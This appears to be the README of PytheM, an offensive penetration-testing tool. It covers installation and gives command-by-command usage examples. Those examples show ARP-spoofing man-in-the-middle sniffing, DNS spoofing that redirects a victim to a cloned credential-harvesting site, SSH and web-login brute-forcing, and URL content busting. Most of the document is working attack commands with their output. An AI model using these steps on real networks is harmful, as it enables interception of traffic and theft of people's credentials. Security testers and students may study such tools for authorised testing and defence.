#Installation

```
$sudo git clone https://github.com/m4n3dw0lf/PytheM/
(OPTIONAL)
plug your Arduino Leonardo
open the arduino IDE > Tools > Board then select Arduino Leonardo
go to Tools> Serial port and check the serial port of the Arduino Leonardo
press CTRL+O
navigate to the directory: path/../PytheM/core/heart/jarvis/
select the jarvis.ino file then upload to the Arduino Leonardo.
(CLOSE OPTIONAL)

$cd PytheM

$sudo pip install -r requirements.txt 
(if NetfilterQueue error)
$sudo apt-get update
$sudo apt-get install build-essential python-dev libnetfilter-queue-dev
$sudo pip install -r requirements.txt
(Close NetfilterQueue error)

(if PyAudio gcc error)
$sudo apt-get update
$sudo apt-get install libasound-dev libjack-jackd2-dev portaudio19-dev python-pyaudio
$sudo pip install -r requiremenst.txt
(Close PyAudio error)

Now you are ready to rock: 
$sudo ./pythem
```
# Examples


##ARP spoofing - Man-in-the-middle HTTP

- commands:
```  
  pythem> set interface
  [+] Enter the interface: wlan0
  pythem> set gateway
  [+] Enter the gateway: 192.168.1.1
  pythem> arpspoof start
  [+] Setting the packet forwarding.
  [+] Iptables redefined.
  [+] ARP spoofing initialized.
  pythem> sniff<br/>
  [+] Enter the filter: http
```

##ARP+DNS spoof - fake page redirect to credential harvester

###(use SET or some site cloner to clone the site of your choice and host in the apache2)<br/> 

- commands:
```
  pythem> set target
  [+] Enter the target(s): 192.168.0.8
  pythem> set interface wlan0
  pythem> set gateway 192.168.0.1
  pythem> arpspoof start
  [+] Setting the packet forwarding.
  [+] Iptables redefined.
  [+] ARP spoofing initialized.
  pythem> dnsspoof start
  [+] Domain to be spoofed: www.google.com
  [+] IP address to be redirected: 192.168.0.6
  [+] DNS spoofing initialized.
  pythem> sniff dns
```

#SSH Brute-Force attack

- commands:
```
  pythem> service ssh start
  pythem> set target 
  [+] Enter the target(s): 127.0.0.1
  pythem> set file wordlist.txt
  pythem> brute-force ssh
  [+] Enter the username to bruteforce: anon123
```

## Web page formulary brute-force

###(First get the source of the web page formulary and get the id= parameter of the login and password)
###(Show the redirect results of the attempt so if goes to a different page may have worked.)

- commands:
```
  pythem> set target http://127.0.0.1/
  pythem> set file
  [+] Enter the path to the file: wordlist.txt
  pythem> brute-force webform
  [+] Brute-Form authentication initialized.

  [+] Enter the input id of the username box: vSIS_ID
  [+] Enter the input id of the password box: vSIS_PASS
  [+] Enter the username to brute-force the formulary: root
```

##URL content buster

- commands:
```
  pythem> set target
  [+] Enter the target(s): http://testphp.vulnweb.com/index.php?id=
  pythem> set file 1to100.txt
  pythem> brute-force url
  [+] Content URL bruter initialized.
```
